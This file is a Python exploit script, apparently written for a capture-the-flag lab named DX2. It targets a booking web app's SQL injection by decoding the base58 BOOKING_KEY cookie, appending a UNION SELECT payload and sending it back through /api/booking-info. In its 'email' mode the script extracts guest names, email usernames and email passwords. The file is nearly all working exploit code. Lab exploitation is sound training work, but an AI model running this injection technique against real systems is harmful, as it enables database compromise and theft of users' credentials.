#!/usr/bin/env python3
"""Inspect the booking SQL injection in the DX2 CTF lab."""

import argparse

import base58
import requests


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("ip")
    parser.add_argument("mode", choices=["schema", "email"])
    args = parser.parse_args()
    base = f"http://{args.ip}"
    session = requests.Session()
    page = session.get(base + "/new-booking", timeout=15)
    page.raise_for_status()
    booking_key = session.cookies["BOOKING_KEY"]
    prefix = base58.b58decode(booking_key).decode()
    if not prefix.startswith("booking_id:"):
        raise RuntimeError("Unexpected booking cookie")
    if args.mode == "schema":
        expression = "GROUP_CONCAT(sql, char(10))"
        table = "sqlite_schema"
    else:
        expression = (
            "GROUP_CONCAT(guest_name || ':' || email_username || ':' || "
            "email_password, char(10))"
        )
        table = "email_access"
    payload = f"{prefix}' UNION SELECT {expression},2 FROM {table};-- -"
    encoded = base58.b58encode(payload.encode()).decode()
    result = session.get(
        base + "/api/booking-info",
        params={"booking_key": encoded},
        timeout=15,
    )
    print(result.status_code, result.text)


if __name__ == "__main__":
    main()
